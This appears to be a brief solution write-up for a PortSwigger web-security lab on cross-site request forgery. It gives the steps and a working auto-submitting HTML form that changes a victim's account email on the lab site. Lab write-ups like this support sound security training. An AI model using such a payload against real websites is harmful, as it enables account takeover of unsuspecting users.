# CSRF
## Lab: CSRF vulnerability with no defenses
<img width="1282" height="346" alt="image" src="https://github.com/user-attachments/assets/17faa5d1-cd71-4fcd-a02f-13379fadcdce" /><br>
### Soln:
**-> Login with the given creds and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
<html>
    <body>
        <form action="https://0a6100f00402965480798ff900440054.web-security-academy.net/my-account/change-email" method="POST">
            <input type="hidden" name="email" value="aa@gmail.com" />
        </form>
        <script>
            document.forms[0].submit();
        </script>
    </body>
</html>
```
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>
